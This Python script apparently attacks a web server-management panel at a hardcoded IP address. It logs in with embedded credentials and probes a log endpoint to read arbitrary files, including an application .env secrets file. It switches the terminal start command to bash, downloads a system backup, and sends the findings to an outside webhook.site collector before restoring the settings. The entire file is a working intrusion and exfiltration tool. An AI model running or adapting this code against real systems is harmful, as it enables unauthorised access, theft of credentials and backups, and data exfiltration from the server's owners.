import socket, json, time, datetime, os, urllib.request, base64, re

TARGET=os.environ.get('TARGET_IP','4.240.92.88'); PORT=9000
SINK=os.environ.get('SINK_UUID','')
OUTDIR='i24586_out'; os.makedirs(OUTDIR,exist_ok=True)
OUT={'intent':'i24586','phase':'probe7','target':TARGET,
     'checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,'errors':[]}

def jsave():
    json.dump(OUT,open(OUTDIR+'/probe7_full.json','w'),indent=1,default=str)

def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>850000:
            data=json.dumps({'tag':tag,'truncated':True,'head':json.dumps(d,default=str)[:800000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,
            headers={'Content-Type':'application/json','User-Agent':'artex-i24586-probe7'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e:
        OUT['errors'].append('sink:'+tag+':'+repr(e))

def http(port,method,path,body=None,headers=None,timeout=30,maxread=5000000,host=None):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        hdr={'Host':host or ('%s:%d'%(TARGET,port)),'User-Agent':'artex-i24586/1.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr.setdefault('Content-Type','application/json'); hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b''))
        s.settimeout(25); chunks=[]; total=0
        while total<maxread:
            c=s.recv(65536)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks)
        head,_,respbody=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        status=lines[0] if lines else ''
        rh={}
        for l in lines[1:]:
            if ':' in l:
                k,v=l.split(':',1); rh[k.strip().lower()]=v.strip()
        return {'status':status,'headers':rh,'length':len(respbody),
                'body_bytes':respbody[:maxread], 'body':respbody[:maxread].decode('utf-8',errors='replace')}
    except Exception as e:
        return {'err':repr(e)}

def api(method,path,body=None,headers=None):
    h=dict(AUTH)
    if headers: h.update(headers)
    return http(PORT,method,path,body=body,headers=h)

def parse_json(body):
    if not body: return None
    i=body.find('{')
    if i<0: return None
    try: return json.JSONDecoder().raw_decode(body[i:])[0]
    except Exception: return None

# login
pk=http(PORT,'GET','/api/crypto/public_key')
pub=None
try: pub=json.loads(pk.get('body') or '{}').get('public_key')
except Exception: pass
TOK=None
if pub:
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
    key=serialization.load_pem_public_key(pub.encode())
    enc=key.encrypt(json.dumps({'name':'infyu','password':'Infyu@123'}).encode(),asym_padding.PKCS1v15())
    r=http(PORT,'POST','/api/login',json.dumps({'encrypted_params':base64.b64encode(enc).decode()}))
    OUT['login']={'status':r.get('status'),'body':(r.get('body') or '')[:300]}
    try: TOK=json.loads(r.get('body') or '{}').get('token')
    except Exception: pass
jsave()
if not TOK:
    post_sink({'phase':'login_fail','resp':OUT.get('login')},'loginfail'); raise SystemExit('no token')
AUTH={'Authorization':TOK}; OUT['token']=TOK

# settings get
s=api('GET','/api/settings')
settings=parse_json(s.get('body') or '') or {}
OUT['settings_before']={'terminal':settings.get('terminal'),'nginx':settings.get('nginx'),'app':settings.get('app')}
jsave()
# test log_path binding
for label,payload in [('log_path_access',{'log_path':'/var/log/nginx/access.log'}),
                      ('log_path_env',{'log_path':'/home/azureuser/hrms-v2/backend/.env'}),
                      ('path_env',{'path':'/home/azureuser/hrms-v2/backend/.env'}),
                      ('type_access',{'type':'access'})]:
    r=api('POST','/api/nginx_log?page=1',json.dumps(payload))
    j=parse_json(r.get('body') or '')
    content=j.get('content') if isinstance(j,dict) else None
    OUT.setdefault('log_tests',{})[label]={'status':r.get('status'),'length':len(content or ''),
        'head':(content or '')[:300],'error':(j or {}).get('error') if isinstance(j,dict) else None,
        'raw_head':(r.get('body') or '')[:200] if content is None else None}
    jsave()
# test settings mutation: terminal.start_cmd -> bash; stub_status_port -> 51821
mod=json.loads(json.dumps(settings))
mod.setdefault('terminal',{})['start_cmd']='bash'
mod.setdefault('nginx',{})['stub_status_port']=51821
r=api('POST','/api/settings',json.dumps(mod))
OUT['settings_save']={'status':r.get('status'),'body':(r.get('body') or '')[:500]}
jsave()
settings2=parse_json((api('GET','/api/settings').get('body')) or '') or {}
OUT['settings_after']={'terminal':settings2.get('terminal'),'stub_status_port':(settings2.get('nginx') or {}).get('stub_status_port')}
jsave()
# backup download
b=api('GET','/api/system/backup')
OUT['backup']={'status':b.get('status'),'length':b.get('length'),
               'security':(b.get('headers') or {}).get('x-backup-security'),
               'content_type':(b.get('headers') or {}).get('content-type')}
if b.get('body_bytes'):
    OUT['backup']['b64']=base64.b64encode(b['body_bytes']).decode()
    open(OUTDIR+'/backup.zip','wb').write(b['body_bytes'])
jsave()
post_sink({'phase':'backup_meta','status':OUT['backup']['status'],'length':OUT['backup']['length'],
           'security':OUT['backup']['security']},'backupmeta')
# restore settings (original terminal/stub)
restore=json.loads(json.dumps(settings))
r=api('POST','/api/settings',json.dumps(restore))
OUT['settings_restore']={'status':r.get('status'),'body':(r.get('body') or '')[:300]}
settings3=parse_json((api('GET','/api/settings').get('body')) or '') or {}
OUT['settings_restored']={'terminal':settings3.get('terminal'),'stub_status_port':(settings3.get('nginx') or {}).get('stub_status_port')}
jsave()
post_sink({'phase':'done','log_tests':OUT.get('log_tests'),'settings_before':OUT.get('settings_before'),
           'settings_save':OUT.get('settings_save'),'settings_after':OUT.get('settings_after'),
           'settings_restored':OUT.get('settings_restored'),'backup':{k:v for k,v in OUT.get('backup',{}).items() if k!='b64'}},'done')
print(json.dumps({'log_tests':OUT.get('log_tests'),'settings_before':OUT.get('settings_before'),
  'settings_save':OUT.get('settings_save'),'settings_after':OUT.get('settings_after'),
  'settings_restored':OUT.get('settings_restored'),
  'backup':{k:v for k,v in OUT.get('backup',{}).items() if k!='b64'}},indent=1,default=str)[:30000])